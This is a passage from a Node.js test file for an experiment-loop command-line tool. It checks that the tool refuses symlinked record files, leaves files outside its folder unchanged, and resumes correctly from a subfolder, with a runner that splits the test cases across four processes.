        fs.symlinkSync(path.join(outside, 'value.txt'), file);
        // A cut last line makes the record itself be written again.
        if (name === 'loop-record.jsonl.tmp') fs.appendFileSync(lab.path(`${RUN}/loop-record.jsonl`), '{"type":');
        const run = step(lab);
        assert.strictEqual(run.code, 0, run.out);
        assert.strictEqual(fs.readFileSync(path.join(outside, 'value.txt'), 'utf8'), '99\n');
        assert.strictEqual(lab.rows().length, command === 'try' ? 2 : 1);
      }));
    }
  }

  for (const [command, step] of Object.entries(nextStep)) {
    test(`${command} refuses a record that is a link and leaves the outside file alone`, (lab) => withOutside(lab, (outside) => {
      lab.start();
      const file = lab.path(`${RUN}/loop-record.jsonl`);
      const target = path.join(outside, 'record.jsonl');
      const before = fs.readFileSync(file, 'utf8');
      fs.writeFileSync(target, before);
      fs.rmSync(file);
      fs.symlinkSync(target, file);
      const run = step(lab);
      assert.strictEqual(run.code, 2, run.out);
      assert.match(run.out, /loop-record\.jsonl is a link/);
      assert.strictEqual(fs.readFileSync(target, 'utf8'), before);
    }));
  }

  test('a run in a subfolder with a scorer link inside the repo resumes, also after a scorer file is gone', (lab) => {
    lab.write('pkg/value.txt', '1\n');
    lab.write('pkg/score.cjs', "console.log(require('fs').readFileSync('value.txt', 'utf8'))\n");
    lab.write('checks/old.txt', 'old\n');
    fs.symlinkSync('../other.txt', lab.path('checks/link.txt'));
    lab.git('add', '.');
    lab.git('commit', '-qm', 'pkg');
    const sub = (...args) => {
      const run = spawnSync(process.execPath, [SCRIPT, ...args], { cwd: lab.path('pkg'), encoding: 'utf8' });
      return { code: run.status, out: run.stdout + run.stderr };
    };
    assert.strictEqual(sub('start', '--out', RUN, '--verify', 'node score.cjs', '--scorer', '../checks').code, 0);
    const resumed = sub('resume', RUN);
    assert.strictEqual(resumed.code, 0, resumed.out);
    fs.rmSync(lab.path('checks/old.txt'));
    assert.match(sub('resume', RUN).out, /scorer files changed since the start: checks\/old\.txt/);
  });
}

// Each case waits on git, so the cases run in four processes at once.
const PARTS = 4;
const part = process.argv[2];

if (part === undefined) {
  const runs = Array.from({ length: PARTS }, (_, i) => new Promise((done) => {
    execFile(process.execPath, [__filename, String(i)], (error, stdout, stderr) => done(stdout + stderr));
  }));
  Promise.all(runs).then((outputs) => {
    const output = outputs.join('');
    process.stdout.write(output);
    // A part that crashed leaves cases without a PASS line, so they count as failed.
    const failed = cases.length - (output.match(/^  PASS: /gm) || []).length;
    console.log(`\n=== Results: ${cases.length - failed}/${cases.length} passed ===${failed ? ` (${failed} FAILED)` : ' (all passed)'}`);
    process.exit(failed ? 1 : 0);
  });
} else {
  for (const { name, body, value } of cases.filter((_, i) => i % PARTS === Number(part))) {
    const lab = new Lab(value);
    try {
      body(lab);
      console.log(`  PASS: ${name}`);
    } catch (error) {
      console.log(`  FAIL: ${name}\n        ${String(error.message).split('\n').slice(0, 6).join('\n        ')}`);
    } finally {
      lab.remove();
    }
  }
}
